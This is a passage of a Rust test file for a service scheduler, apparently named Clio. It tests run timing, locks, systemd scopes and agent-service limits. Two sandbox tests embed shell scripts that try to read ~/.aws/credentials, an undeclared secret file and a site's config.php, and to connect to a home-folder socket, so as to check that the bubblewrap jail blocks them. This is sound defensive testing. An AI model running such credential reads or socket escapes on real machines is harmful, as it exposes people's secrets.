        fs::set_permissions(&fake, fs::Permissions::from_mode(0o755)).unwrap();
        let e = crate::cli::timer::enable_in(&home, Path::new("/usr/local/bin/clio"), Some(&fake))
            .unwrap_err();
        assert!(
            e.starts_with("systemctl --user daemon-reload failed")
                && e.ends_with(": Failed to connect to bus: No such file or directory"),
            "{e}"
        );
    }

    // S-69: `run-due` runs what is due and only that; a gap of any length gives one run.
    #[test]
    fn next_runs_lists_the_services_that_are_on_soonest_first() {
        let t = tmp();
        let d = dirs_in(t.path());
        let now = 1_800_000_000_000;
        assert!(next_runs(&d, now).is_empty(), "no services");
        approve(&d, &manifest("hourly", "true"), &[]);
        let mut every2 = manifest("two-hourly", "true");
        every2.schedule.every = "2h".into();
        approve(&d, &every2, &[]);
        approve(&d, &manifest("off", "true"), &[]);
        skills::set_enabled_in(
            &root(&d),
            Kind::Service,
            "off",
            false,
            skills::OFF_BY_PERSON,
        )
        .unwrap();
        // Never run: due now. Ran 20 minutes ago: in 40 more (hourly), in 100 (two-hourly).
        assert_eq!(
            next_runs(&d, now),
            [("hourly".to_owned(), now), ("two-hourly".to_owned(), now)]
        );
        for n in ["hourly", "two-hourly"] {
            let run = sv::Run {
                start_ms: now - 20 * 60_000,
                outcome: "ok".into(),
                ..Default::default()
            };
            fs::create_dir_all(root(&d).join("runs")).unwrap();
            fs::write(
                root(&d).join("runs").join(format!("{n}.json")),
                serde_json::to_string(&[run]).unwrap(),
            )
            .unwrap();
        }
        assert_eq!(
            next_runs(&d, now),
            [
                ("hourly".to_owned(), now + 40 * 60_000),
                ("two-hourly".to_owned(), now + 100 * 60_000)
            ]
        );
    }

    // A service waiting for the vault or a secret is tried again only `WAIT_RETRY_MS` after that
    // try (`due_now`): its next run says so, not "now".
    #[test]
    fn next_runs_of_a_waiting_service_is_its_retry() {
        let t = tmp();
        let d = dirs_in(t.path());
        let now = 1_800_000_000_000;
        approve(&d, &manifest("keyed", "true"), &[]);
        let waited = |ago: i64| {
            let run = sv::Run {
                start_ms: now - ago,
                outcome: "waiting".into(),
                ..Default::default()
            };
            fs::create_dir_all(root(&d).join("runs")).unwrap();
            fs::write(
                root(&d).join("runs").join("keyed.json"),
                serde_json::to_string(&[run]).unwrap(),
            )
            .unwrap();
        };
        waited(5 * 60_000);
        assert_eq!(
            next_runs(&d, now),
            [("keyed".to_owned(), now - 5 * 60_000 + WAIT_RETRY_MS)]
        );
        // Past the retry: due now, as `due_now` says.
        waited(WAIT_RETRY_MS + 60_000);
        assert_eq!(next_runs(&d, now), [("keyed".to_owned(), now)]);
    }

    #[test]
    fn run_due_runs_what_is_due_once() {
        let Some(jail) = bwrap() else { return };
        let t = tmp();
        let d = dirs_in(t.path());
        let r = runner(&d, &jail, t.path());
        approve(
            &d,
            &manifest("hourly", "echo x >> \"$CLIO_STATE_DIR/n\""),
            &[],
        );
        let now = now_ms();
        assert_eq!(run_due(&r, now), ["hourly: ok"]);
        assert!(
            run_due(&r, now + 60_000).is_empty(),
            "not due a minute later"
        );
        assert_eq!(
            run_due(&r, now + 3 * 3_600_000),
            ["hourly: ok"],
            "one catch-up after a gap"
        );
        assert_eq!(
            fs::read_to_string(root(&d).join("state/hourly/n")).unwrap(),
            "x\nx\n"
        );
        skills::set_enabled_in(
            &root(&d),
            Kind::Service,
            "hourly",
            false,
            skills::OFF_BY_PERSON,
        )
        .unwrap();
        assert!(
            run_due(&r, now + 9 * 3_600_000).is_empty(),
            "an off service is not run"
        );
    }

    /// A Unix socket at `path` (this test's own), accepting.
    fn listening(path: &Path) -> std::os::unix::net::UnixListener {
        let l = std::os::unix::net::UnixListener::bind(path).unwrap();
        let c = l.try_clone().unwrap();
        std::thread::spawn(move || {
            for s in c.incoming().flatten() {
                drop(s);
            }
        });
        l
    }

    // S-69, with `bwrap`: a run sees nothing of the home but what it declared. A socket in the
    // home (a process manager's, a terminal multiplexer's: the way out of the jail) cannot be
    // connected to; a file outside `reads` and a credentials folder cannot be read; a declared
    // read path is read and not written; what it writes and makes is private (`umask 077`).
    #[test]
    fn a_run_sees_nothing_of_the_home_but_what_it_declared() {
        let Some(jail) = bwrap() else { return };
        if !Path::new("/usr/bin/python3").is_file() {
            eprintln!("SKIPPED (no python3 to connect with; nothing was tested)");
            return;
        }
        let t = tmp();
        let d = dirs_in(t.path());
        let r = runner(&d, &jail, t.path());
        let (notes, out) = (d.home.join("notes"), d.home.join("out"));
        for p in [&notes, &out, &d.home.join(".aws")] {
            fs::create_dir_all(p).unwrap();
        }
        fs::write(notes.join("a.txt"), "the notes\n").unwrap();
        fs::write(d.home.join("secret.txt"), "not declared").unwrap();
        fs::write(d.home.join(".aws/credentials"), "aws key").unwrap();
        let sock = d.home.join("pm.sock");
        let _l = listening(&sock);
        let q = |p: &Path| quote(&p.display().to_string());
        let script = format!(
            "python3 -I -c 'import socket,sys; s=socket.socket(socket.AF_UNIX); s.connect(sys.argv[1])' {sock} 2>/dev/null && echo LEAK socket\n\
             cat {secret} 2>/dev/null && echo LEAK secret\n\
             cat {aws} 2>/dev/null && echo LEAK aws\n\
             cat {notes}/a.txt\n\
             echo x > {notes}/new 2>/dev/null && echo LEAK wrote-a-read-path\n\
             echo s > \"$CLIO_STATE_DIR/s\"\n\
             mkdir \"$CLIO_STATE_DIR/d\"\n\
             echo o > {out}/o\n",
            sock = q(&sock),
            secret = q(&d.home.join("secret.txt")),
            aws = q(&d.home.join(".aws/credentials")),
            notes = q(&notes),
            out = q(&out),
        );
        let mut m = manifest("reader", "bash run.sh");
        m.reads = vec![notes.display().to_string()];
        m.writes = vec![out.display().to_string()];
        approve(
            &d,
            &m,
            &[SkillFile {
                path: "run.sh".into(),
                content: script,
            }],
        );
        let x = run_now(&r, "reader", "person");
        assert_eq!(x.outcome, "ok", "{x:?}");
        assert!(!x.tail.contains("LEAK"), "{}", x.tail);
        assert!(x.tail.contains("the notes"), "{}", x.tail);
        assert_eq!(x.limits, "per-process");
        assert!(!notes.join("new").exists());
        for f in [root(&d).join("state/reader/s"), out.join("o")] {
            assert_eq!(
                fs::metadata(&f).unwrap().permissions().mode() & 0o777,
                0o600,
                "{}",
                f.display()
            );
        }
        let dir = root(&d).join("state/reader/d");
        assert_eq!(
            fs::metadata(&dir).unwrap().permissions().mode() & 0o777,
            0o700
        );
        // Outside the jail the socket does connect: the check above is a real one.
        assert!(std::os::unix::net::UnixStream::connect(&sock).is_ok());
    }

    /// A stand-in for `/var/www` (a site's files, world-readable) and a folder declared to be read,
    /// both really under `/var`; `None` (the test says it was skipped) when `/var/tmp` is not
    /// writable here.
    pub(crate) fn var_www() -> Option<(TempDir, PathBuf, PathBuf)> {
        let Ok(v) = TempDir::new_in("/var/tmp") else {
            eprintln!("SKIPPED (/var/tmp is not writable here, nothing was tested)");
            return None;
        };
        // As the kernel names it: on macOS `/var` is a link, and a link is never a path to name.
        let root = v.path().canonicalize().unwrap();
        let (site, open) = (root.join("www/site"), root.join("open"));
        for p in [&site, &open] {
            fs::create_dir_all(p).unwrap();
        }
        fs::write(site.join("config.php"), "db password").unwrap();
        fs::write(open.join("a.txt"), "declared\n").unwrap();
        for p in [root.clone(), root.join("www"), site.clone(), open.clone()] {
            fs::set_permissions(&p, fs::Permissions::from_mode(0o755)).unwrap();
        }
        for f in [site.join("config.php"), open.join("a.txt")] {
            fs::set_permissions(&f, fs::Permissions::from_mode(0o644)).unwrap();
        }
        Some((v, site.join("config.php"), open))
    }

    /// How many entries a run sees in the hidden root `r`: one for each first folder under it of
    /// a piece Clio shows (bwrap makes its mount point), and nothing else. A CI runner keeps its
    /// toolchains under `/opt`, so a root is not simply empty.
    pub(crate) fn shown_in(r: &str, shown: &[PathBuf]) -> usize {
        shown
            .iter()
            .filter_map(|p| p.strip_prefix(r).ok()?.components().next())
            .collect::<std::collections::HashSet<_>>()
            .len()
    }

    // S-69, with bwrap: the machine's data outside the home is hidden too (`/var`, `/srv`, `/opt`,
    // `/mnt`, `/media`, `/root`, every home): a site's world-readable files under `/var` are not
    // readable from a run; a folder there it declared to read is, read-only.
    #[test]
    fn a_run_sees_nothing_of_var_but_what_it_declared() {
        let Some(jail) = bwrap() else { return };
        let Some((_v, site, open)) = var_www() else {
            return;
        };
        let t = tmp();
        let d = dirs_in(t.path());
        let r = runner(&d, &jail, t.path());
        let q = |p: &Path| quote(&p.display().to_string());
        let script = format!(
            "cat {site} 2>/dev/null && echo LEAK site\n\
             for r in /srv /opt /mnt /media /root; do echo \"ROOT $r $(ls -A \"$r\" 2>/dev/null | wc -l)\"; done\n\
             cat {open}/a.txt\n\
             echo x > {open}/new 2>/dev/null && echo LEAK wrote-a-read-path\n\
             echo s > \"$CLIO_STATE_DIR/n\"\n",
            site = q(&site),
            open = q(&open),
        );
        let mut m = manifest("var-reader", "bash run.sh");
        m.reads = vec![open.display().to_string()];
        approve(
            &d,
            &m,
            &[SkillFile {
                path: "run.sh".into(),
                content: script,
            }],
        );
        let x = r.run("var-reader", "person").unwrap().unwrap();
        assert_eq!(x.outcome, "ok", "{x:?}");
        assert!(!x.tail.contains("LEAK"), "{}", x.tail);
        assert!(x.tail.contains("declared"), "{}", x.tail);
        // Nothing of the roots but the pieces shown (the run's files live under `t`).
        let shown = [t.path().to_path_buf(), open.clone()];
        for root in ["/srv", "/opt", "/mnt", "/media", "/root"] {
            let line = format!("ROOT {root} {}", shown_in(root, &shown));
            assert!(x.tail.lines().any(|l| l == line), "{line}\n{}", x.tail);
        }
        assert!(!open.join("new").exists());
        // Outside the jail the site's file is readable: the check above is a real one.
        assert!(fs::read_to_string(&site).is_ok());
    }

    // S-69: a service waiting for the vault is tried again by the timer at most every 15
    // minutes; a run held by its lock, or no longer due once the lock is taken, is skipped.
    #[test]
    fn a_waiting_service_backs_off_and_the_lock_and_due_are_checked_again() {
        let Some(jail) = bwrap() else { return };
        let t = tmp();
        let d = dirs_in(t.path());
        let mut r = runner(&d, &jail, t.path());
        r.gateway = None;
        let mut m = manifest("keyed", "true");
        m.network = vec!["api.example.com".into()];
        m.secrets = vec![sv::SecretUse {
            name: "k".into(),
            env: "K".into(),
            host: "api.example.com".into(),
        }];
        approve(&d, &m, &[]);
        let now = now_ms();
        assert_eq!(run_due(&r, now), ["keyed: waiting"]);
        assert!(
            run_due(&r, now + 60_000).is_empty(),
            "not again a minute later"
        );
        assert!(run_due(&r, now + WAIT_RETRY_MS - 60_000).is_empty());
        assert_eq!(
            run_due(&r, now + WAIT_RETRY_MS + 60_000),
            ["keyed: waiting"]
        );
        assert_eq!(take_notices(&d).len(), 1, "told once");
        // The person can still run it by hand.
        assert_eq!(run_now(&r, "keyed", "person").outcome, "waiting");

        approve(&d, &manifest("busy", "true"), &[]);
        let lp = root(&d).join("locks/busy.lock");
        let held = fs::OpenOptions::new()
            .create(true)
            .truncate(false)
            .write(true)
            .open(&lp)
            .unwrap();
        rustix::fs::flock(&held, rustix::fs::FlockOperation::LockExclusive).unwrap();
        assert!(r.run_checked("busy", "timer", Some(now)).unwrap().is_none());
        drop(held);
        let x = r.run_checked("busy", "timer", Some(now)).unwrap().unwrap();
        assert_eq!(x.outcome, "ok");
        // It ran meanwhile: no longer due when its lock is taken again.
        assert!(r.run_checked("busy", "timer", Some(now)).unwrap().is_none());
    }

    // S-69: a child this `clio` forks keeps a copy of every open file until it execs, a
    // service's lock among them: a run that starts in that instant is not skipped as busy.
    #[test]
    fn a_run_gets_its_lock_past_the_copy_a_child_holds_for_an_instant() {
        let Some(jail) = bwrap() else { return };
        let t = tmp();
        let d = dirs_in(t.path());
        let r = runner(&d, &jail, t.path());
        approve(&d, &manifest("busy", "true"), &[]);
        let locks = root(&d).join("locks");
        mkdir_private(&locks).unwrap();
        let held = fs::OpenOptions::new()
            .create(true)
            .truncate(false)
            .write(true)
            .open(locks.join("busy.lock"))
            .unwrap();
        rustix::fs::flock(&held, rustix::fs::FlockOperation::LockExclusive).unwrap();
        // The lock goes to a child as its standard input: only the child holds it, for a fifth
        // of a second.
        let mut child = std::process::Command::new("sleep")
            .arg("0.2")
            .stdin(std::process::Stdio::from(held))
            .spawn()
            .unwrap();
        let x = r.run_checked("busy", "timer", Some(now_ms())).unwrap();
        assert_eq!(x.map(|x| x.outcome), Some("ok".into()), "skipped as busy");
        child.wait().unwrap();
    }

    /// What the outside tool's double logged. On macOS the guard is started and not waited for
    /// (`outside::start_detached`): the log is read once it has been still for a moment.
    pub(crate) fn logged(tool: &Path) -> String {
        let read = || fs::read_to_string(format!("{}.log", tool.display())).unwrap_or_default();
        if !cfg!(target_os = "macos") {
            return read();
        }
        let mut last = read();
        for _ in 0..20 {
            std::thread::sleep(Duration::from_millis(150));
            let now = read();
            if now == last && !now.is_empty() {
                break;
            }
            last = now;
        }
        last
    }

    /// The line the outside tool's double logs for a run of `rest` stopped after `secs`:
    /// `systemd-run`'s on Linux, Clio's guard's on macOS (`outside::start_detached`).
    pub(crate) fn scope_line(secs: Option<u64>, rest: &str) -> String {
        if cfg!(target_os = "macos") {
            let secs = secs.map(|s| format!("--secs {s} ")).unwrap_or_default();
            format!("outside-guard {secs}-- {rest}")
        } else {
            let secs = secs
                .map(|s| format!("-p RuntimeMaxSec={s} "))
                .unwrap_or_default();
            format!("--user --scope --quiet --collect {secs}-- {rest}")
        }
    }

    /// A stand-in for the outside tool in `dir` (`systemd-run` on Linux, the `clio` that runs the
    /// guard on macOS): logs its arguments; `ok` exits 0 without running anything (as a scope
    /// that took the command away), else fails (no scope; on macOS nobody waits to see it).
    pub(crate) fn fake_systemd_run(dir: &Path, ok: bool) -> PathBuf {
        let p = dir.join(if ok { "sr-ok" } else { "sr-fails" });
        let body = format!(
            "#!/bin/sh\necho \"$@\" >> \"$0.log\"\nexit {}\n",
            if ok { 0 } else { 1 }
        );
        // Written by a child, never through a descriptor of this process: a thread of another
        // test that forks while it is open would hold it, and running it would fail (ETXTBSY).
        let st = std::process::Command::new("sh")
            .args([
                "-c",
                "printf '%s' \"$1\" > \"$2\" && chmod 755 \"$2\"",
                "sh",
            ])
            .arg(&body)
            .arg(&p)
            .status()
            .unwrap();
        assert!(st.success());
        p
    }

    // S-69: with scopes, each due service starts in its own (`clio services run-timer <name>`)
    // and is not waited for; when its scope does not start, it runs here as before.
    #[test]
    fn run_due_starts_each_service_in_its_own_scope_or_runs_it_here() {
        let Some(jail) = bwrap() else { return };
        let t = tmp();
        let d = dirs_in(t.path());
        approve(
            &d,
            &manifest("hourly", "echo x >> \"$CLIO_STATE_DIR/n\""),
            &[],
        );
        let ok = fake_systemd_run(t.path(), true);
        let scoped = jail.clone().with_scope(Some(ok.clone()));
        let r = runner(&d, &scoped, t.path());
        let now = now_ms();
        assert_eq!(run_due(&r, now), ["hourly: started in a scope of its own"]);
        assert_eq!(
            fs::read_to_string(format!("{}.log", ok.display())).unwrap(),
            format!(
                "--user --scope --quiet --collect -- {} services run-timer hourly\n",
                r.exe.display()
            )
        );
        assert!(!root(&d).join("state/hourly/n").exists(), "not run here");
        let fails = jail
            .clone()
            .with_scope(Some(fake_systemd_run(t.path(), false)));
        let r = runner(&d, &fails, t.path());
        assert_eq!(run_due(&r, now), ["hourly: ok"]);
        assert_eq!(
            fs::read_to_string(root(&d).join("state/hourly/n")).unwrap(),
            "x\n"
        );
    }

    // S-69: removing a service takes its state and its runs with it (kept in `removed/`): a later
    // service of the same name starts with neither. Not while it runs.
    #[test]
    fn a_removed_service_takes_its_state_and_runs_and_a_new_one_starts_empty() {
        let t = tmp();
        let d = dirs_in(t.path());
        let root = root(&d);
        approve(&d, &manifest("gone", "true"), &[]);
        fs::write(state_dir(&root, "gone").join("seen"), "old state").unwrap();
        let run = Run {
            start_ms: 1,
            ms: 1,
            version: 1,
            outcome: "ok".into(),
            exit: Some(0),
            why: String::new(),
            tail: "old output".into(),
            by: "timer".into(),
            ..Run::default()
        };
        save_run(&root, "gone", run).unwrap();
        mkdir_private(&root.join("locks")).unwrap();
        let held = fs::OpenOptions::new()
            .create(true)
            .truncate(false)
            .write(true)
            .open(root.join("locks/gone.lock"))
            .unwrap();
        rustix::fs::flock(&held, rustix::fs::FlockOperation::LockExclusive).unwrap();
        assert!(
            skills::remove_in(&root, Kind::Service, "gone").is_err(),
            "not while it runs"
        );
        drop(held);
        skills::remove_in(&root, Kind::Service, "gone").unwrap();
        let kept = fs::read_dir(root.join("removed"))
            .unwrap()
            .next()
            .unwrap()
            .unwrap()
            .path();
        assert_eq!(
            fs::read_to_string(kept.join("state/seen")).unwrap(),
            "old state"
        );
        assert!(
            fs::read_to_string(kept.join("runs.json"))
                .unwrap()
                .contains("old output")
        );
        approve(&d, &manifest("gone", "true"), &[]);
        assert_eq!(fs::read_dir(state_dir(&root, "gone")).unwrap().count(), 0);
        assert!(sv::runs(&root, "gone").is_empty());
    }

    /// An agent service that writes `write` (there when it is approved).
    fn agent_manifest(name: &str, write: &Path) -> Manifest {
        let mut m = manifest(name, "");
        m.verify = String::new();
        m.limits = sv::DEFAULT_LIMITS;
        m.writes = vec![write.display().to_string()];
        m.agent = Some(sv::AgentPart {
            instruction: "Write today's note.".into(),
            web: vec![],
            limits: sv::AGENT_DEFAULT_LIMITS,
            model: None,
        });
        m
    }

    /// An approved agent service `research`, its folder there, that reads, calls the web and runs
    /// daily at 10:00 (the instruction has three lines).
    fn research(d: &Dirs) -> Manifest {
        let folder = d.home.join("Vault/Research");
        fs::create_dir_all(&folder).unwrap();
        let mut m = agent_manifest("research", &folder);
        m.schedule = sv::Schedule {
            every: "1d".into(),
            at: Some("10:00".into()),
        };
        fs::create_dir_all(d.home.join("Vault/Sources")).unwrap();
        m.reads = vec![d.home.join("Vault/Sources").display().to_string()];
        let a = m.agent.as_mut().unwrap();
        a.instruction = "Search the web for today's news.\nWrite one note.\nEnd with: done.".into();
        a.web = vec!["tavily.search".into(), "tavily.extract".into()];
        approve(d, &m, &[]);
        m
    }

    #[test]
    fn the_list_names_an_agent_service() {
        let t = tmp();
        let d = dirs_in(t.path());
        research(&d);
        approve(&d, &manifest("plain", "true"), &[]);
        let l = list_lines(&d).join("\n");
        assert!(
            l.contains("research · agent [on] · every day at 10:00 · next "),
            "{l}"
        );
        assert!(
            l.contains("plain [on]") && !l.contains("plain · agent"),
            "{l}"
        );
    }

    // S-78: the person's `run` of an agent service starts it detached, in a scope stopped from
    // outside past its time (`RuntimeMaxSec` = seconds + 300), and says so; with no
    // `systemd-run` it is refused with the same words as the timer's. A command service is run
    // here, as before.
    #[test]
    fn run_of_an_agent_service_starts_it_in_the_background_in_a_scope() {
        let t = tmp();
        let d = dirs_in(t.path());
        research(&d);
        let sr = fake_systemd_run(t.path(), true);
        let exe = Path::new("/bin/clio");
        let said = run_now_with(&d, "research", Some(&sr), exe).unwrap();
        assert_eq!(
            said,
            "«research» started in the background; its result comes as a notice"
        );
        let log = logged(&sr);
        assert!(log.contains(scope_line(Some(2100), "").trim_end()), "{log}");
        assert!(
            log.trim_end()
                .ends_with("/bin/clio services run-now research --by person"),
            "{log}"
        );
        assert!(
            sv::runs(&root(&d), "research").is_empty(),
            "nothing ran here"
        );
        // Clio's own request (after the person's yes) is the same, by `clio`.
        match run_for_with(&d, "research", "clio", Some(&sr), exe).unwrap() {
            Went::Background(_) => {}
            Went::Ran(_) => panic!("an agent service never runs here"),
        }
        let log = logged(&sr);
        assert!(
            log.trim_end().ends_with("run-now research --by clio"),
            "{log}"
        );
        let e = run_now_with(&d, "research", None, exe).unwrap_err();
        assert!(e.contains(&no_scope()), "{e}");
        // What the detached run would find is said now and nothing is started: a run of it going
        // (its lock), another agent service running (the agent lock), or it being off.
        let started = |sr: &Path| logged(sr).lines().count();
        let before = started(&sr);
        let own = lock_file(&root(&d), "research.lock").unwrap();
        assert!(crate::cli::lock_now(&own));
        assert_eq!(
            run_now_with(&d, "research", Some(&sr), exe).unwrap(),
            "«research» is running already: nothing was started"
        );
        drop(own);
        let agent = lock_file(&root(&d), AGENT_LOCK).unwrap();
        assert!(crate::cli::lock_now(&agent));
        let e = run_now_with(&d, "research", Some(&sr), exe).unwrap_err();
        assert!(e.contains("another agent service is running"), "{e}");
        drop(agent);
        let off = skills::OFF_BY_PERSON;
        skills::set_enabled_in(&root(&d), Kind::Service, "research", false, off).unwrap();
        let e = run_now_with(&d, "research", Some(&sr), exe).unwrap_err();
        assert!(e.contains("«research» is off ("), "{e}");
        assert_eq!(started(&sr), before, "nothing was started");
        skills::set_enabled_in(&root(&d), Kind::Service, "research", true, "").unwrap();
        // On macOS the guard is started and not waited for: a run that fails there is the
        // guard's to stop, not a start that failed.
        if cfg!(target_os = "macos") {
            return;
        }
        let e = run_now_with(
            &d,
            "research",
            Some(&fake_systemd_run(t.path(), false)),
            exe,
        )
        .unwrap_err();
        assert!(e.contains("did not start"), "{e}");
    }

    #[test]
    fn show_prints_the_instruction_whole() {
        let t = tmp();
        let d = dirs_in(t.path());
        let m = research(&d);
        let l = show_lines(&d, "research").unwrap().join("\n");
        for want in [
            "instruction:\n  Search the web for today's news.\n  Write one note.\n  End with: done.",
            &format!("writes: {}", m.writes[0]),
            &format!("reads: {}", m.reads[0]),
            "web tools: tavily.search, tavily.extract",
            "limits: 100 steps · 1800 s · $1.00 · 30 web calls",
        ] {
            assert!(l.contains(want), "{want}\n{l}");
        }
        assert!(!l.contains("command:"), "{l}");
    }

    #[test]
    fn logs_show_each_runs_files_and_refusals() {
        let t = tmp();
        let d = dirs_in(t.path());
        research(&d);
        let run = |outcome: &str, report: &str, id: Option<&str>| Run {
            start_ms: now_ms(),
            ms: 2000,
            version: 1,
            outcome: outcome.into(),
            by: "timer".into(),
            report: report.into(),
            files: (0..12)
                .map(|i| format!("/h/Vault/Research/n{i}.md"))
                .collect(),
            refused: vec!["write /h/Vault/.obsidian/x: outside this service's scope".into()],
            run: id.map(str::to_owned),
            ..Run::default()
        };
        save_run(
            &root(&d),
            "research",
            run("attention", "\nFound three items.\nMore.", Some("r1")),
        )
        .unwrap();
        let l = logs_lines(&d, "research").unwrap().join("\n");
        for want in [
            "attention",
            "  report: Found three items.",
            "  wrote: /h/Vault/Research/n0.md",
            "  wrote: and 2 more",
            "  refused: write /h/Vault/.obsidian/x: outside this service's scope",
            &format!("  whole report: {}/r1/report.md", d.runs.display()),
        ] {
            assert!(l.contains(want), "{want}\n{l}");
        }
        assert!(!l.contains("More.") && !l.contains("n11.md"), "{l}");
    }

    // S-78: only one agent service runs at a time: while one holds the agent lock, another due
    // is skipped (still due, so the next minute tries again); once it ends, the other runs.
    #[test]
    fn two_agent_services_due_at_once_run_one_after_the_other() {
        let Ok(jail) = HostJail::with(Launcher::Bwrap) else {
            eprintln!("SKIPPED: a Runner needs bwrap, which is not here");
            return;
        };
        let t = tmp();
        let d = crate::cli::agent_service::tests::judge_off(t.path());
        let notes = d.home.join("Notes");
        fs::create_dir_all(&notes).unwrap();
        approve(&d, &agent_manifest("first", &notes), &[]);
        approve(&d, &agent_manifest("second", &notes), &[]);
        let r = runner(&d, &jail, t.path());
        let locks = root(&d).join("locks");
        mkdir_private(&locks).unwrap();
        let held = fs::OpenOptions::new()
            .create(true)
            .truncate(false)
            .write(true)
            .open(locks.join(AGENT_LOCK))
            .unwrap();
        rustix::fs::flock(&held, rustix::fs::FlockOperation::LockExclusive).unwrap();
        let now = now_ms();
        assert!(
            r.run_checked("second", "timer", Some(now))
                .unwrap()
                .is_none()
        );
        assert!(sv::runs(&root(&d), "second").is_empty(), "nothing recorded");
        drop(held);
        let x = r
            .run_checked("second", "timer", Some(now))
            .unwrap()
            .unwrap();
        assert_eq!(x.outcome, "waiting", "{x:?}");
        assert!(x.why.contains("judge"), "{x:?}");
    }

    // S-78: a write folder gone since the approval (with its parent, or alone) fails the run
    // before any session starts, and is never made again.
    #[test]
    fn a_write_folder_gone_since_approval_is_a_failed_run_not_a_panic() {
        let Ok(jail) = HostJail::with(Launcher::Bwrap) else {
            eprintln!("SKIPPED: a Runner needs bwrap, which is not here");
            return;
        };
        let t = tmp();
        let d = crate::cli::agent_service::tests::judge_off(t.path());
        let folder = d.home.join("Vault/Research");
        fs::create_dir_all(&folder).unwrap();
        approve(&d, &agent_manifest("gone", &folder), &[]);
        let r = runner(&d, &jail, t.path());
        for gone in [folder.clone(), d.home.join("Vault")] {
            fs::create_dir_all(&folder).unwrap();
            fs::remove_dir_all(&gone).unwrap();
            let x = run_now(&r, "gone", "person");
            assert_eq!(x.outcome, "failed", "{x:?}");
            assert!(x.why.contains("writes"), "{x:?}");
            assert!(x.run.is_none(), "no session: {x:?}");
            assert!(!folder.exists(), "never made again");
        }
    }

    // S-78: three failed agent runs pause it, as a service's; each run is one notice, given to
    // the model, and none of them is also a quiet service notice.
    #[test]
    fn three_failed_agent_runs_pause_it() {
        let Ok(jail) = HostJail::with(Launcher::Bwrap) else {
            eprintln!("SKIPPED: a Runner needs bwrap, which is not here");
            return;
        };
        let t = tmp();
        let d = crate::cli::agent_service::tests::judge_off(t.path());
        let folder = d.home.join("Vault/Research");
        fs::create_dir_all(&folder).unwrap();
        approve(&d, &agent_manifest("gone", &folder), &[]);
        fs::remove_dir_all(d.home.join("Vault")).unwrap();
        let r = runner(&d, &jail, t.path());
        for _ in 0..3 {
            assert_eq!(run_now(&r, "gone", "timer").outcome, "failed");
        }
        let rec = skills::record(&root(&d), "gone").unwrap();
        assert_eq!(
            (rec.enabled, rec.off.as_deref()),
            (false, Some(PAUSED_FAILS))
        );
        let quiet = take_notices(&d);
        assert_eq!(quiet.len(), 1, "only the pause: {quiet:?}");
        assert!(quiet[0].contains(PAUSED_FAILS), "{quiet:?}");
        let agent = crate::cli::agent_service::take_notices(&d);
        assert_eq!(agent.len(), 3, "{agent:?}");
        assert!(agent[0].contains("failed: writes"), "{agent:?}");
    }

    // S-78: run-due starts an agent service in a scope stopped from outside past its time; with
    // no `systemd-run`, it does not run, and the person is told once.
    #[test]
    fn run_due_starts_an_agent_service_only_in_a_scope_with_its_time() {
        let Ok(jail) = HostJail::with(Launcher::Bwrap) else {
            eprintln!("SKIPPED: a Runner needs bwrap, which is not here");
            return;
        };
        let t = tmp();
        let d = crate::cli::agent_service::tests::judge_off(t.path());
        let notes = d.home.join("Notes");
        fs::create_dir_all(&notes).unwrap();
        approve(&d, &agent_manifest("research", &notes), &[]);
        let now = now_ms();
        let bare = jail.clone().with_scope(None);
        let r = runner(&d, &bare, t.path());
        assert_eq!(run_due(&r, now).len(), 1);
        assert_eq!(run_due(&r, now).len(), 1);
        assert!(sv::runs(&root(&d), "research").is_empty(), "it did not run");
        let told = take_notices(&d);
        assert_eq!(told.len(), 1, "told once: {told:?}");
        assert!(told[0].contains(crate::cli::outside::MISSING), "{told:?}");
        let fails = jail
            .clone()
            .with_scope(Some(fake_systemd_run(t.path(), false)));
        let r = runner(&d, &fails, t.path());
        assert_eq!(run_due(&r, now).len(), 1);
        assert!(sv::runs(&root(&d), "research").is_empty(), "not run here");
        let told = take_notices(&d);
        assert!(
            told.len() == 1 && told[0].contains("its scope did not start"),
            "{told:?}"
        );
        let ok = fake_systemd_run(t.path(), true);
        let scoped = jail.clone().with_scope(Some(ok.clone()));
        let r = runner(&d, &scoped, t.path());
        assert_eq!(
            run_due(&r, now),
            ["research: started in a scope of its own"]
        );
        let secs = sv::AGENT_DEFAULT_LIMITS.seconds + 300;
        assert_eq!(
            fs::read_to_string(format!("{}.log", ok.display())).unwrap(),
            format!(
                "--user --scope --quiet --collect -p RuntimeMaxSec={secs} -- {} services run-timer research\n",
                r.exe.display()
            )
        );
    }

    // A service with a command may write its own state folder: a marker found there is no run
    // stopped from outside, only removed.
    #[test]
    fn a_command_services_stray_marker_is_no_stopped_run() {
        let Some(jail) = bwrap() else { return };
        let t = tmp();
        let d = dirs_in(t.path());
        approve(&d, &manifest("plain", "true"), &[]);
        let marker = state_dir(&root(&d), "plain").join(AGENT_STARTED);
        fs::write(&marker, "1\ntimer").unwrap();
        let r = runner(&d, &jail, t.path());
        run_now(&r, "plain", "person");
        assert!(!marker.exists());
        assert!(
            !sv::runs(&root(&d), "plain")
                .iter()
                .any(|x| x.why == STOPPED_OUTSIDE)
        );
    }

    // S-78: a run stopped from outside (its scope's RuntimeMaxSec) never recorded itself: the
    // marker it left is found under its lock next time, recorded as a failed run (one notice),
    // and three of them pause it.
    #[test]
    fn an_agent_run_stopped_from_outside_is_a_failed_run_and_three_pause_it() {
        let Ok(jail) = HostJail::with(Launcher::Bwrap) else {
            eprintln!("SKIPPED: a Runner needs bwrap, which is not here");
            return;
        };
        let t = tmp();
        let d = crate::cli::agent_service::tests::judge_off(t.path());
        let notes = d.home.join("Notes");
        fs::create_dir_all(&notes).unwrap();
        approve(&d, &agent_manifest("killed", &notes), &[]);
        let r = runner(&d, &jail, t.path());
        let marker = state_dir(&root(&d), "killed").join(AGENT_STARTED);
        for i in 1..=3 {
            fs::write(&marker, format!("{i}\ntimer")).unwrap();
            let _ = r.run_checked("killed", "timer", Some(now_ms()));
            assert!(!marker.exists(), "the marker is gone once recorded");
            let stopped: Vec<Run> = sv::runs(&root(&d), "killed")
                .into_iter()
                .filter(|x| x.why == STOPPED_OUTSIDE)
                .collect();
            assert_eq!(stopped.len(), i as usize, "{stopped:?}");
            let last = stopped.last().unwrap();
            assert_eq!(
                (last.outcome.as_str(), last.start_ms, last.by.as_str()),
                ("failed", i, "timer")
            );
        }
        let rec = skills::record(&root(&d), "killed").unwrap();
        assert_eq!(
            (rec.enabled, rec.off.as_deref()),
            (false, Some(PAUSED_FAILS))
        );
        let told = crate::cli::agent_service::take_notices(&d);
        assert_eq!(
            told.iter().filter(|n| n.contains(STOPPED_OUTSIDE)).count(),
            3,
            "{told:?}"
        );
    }
}
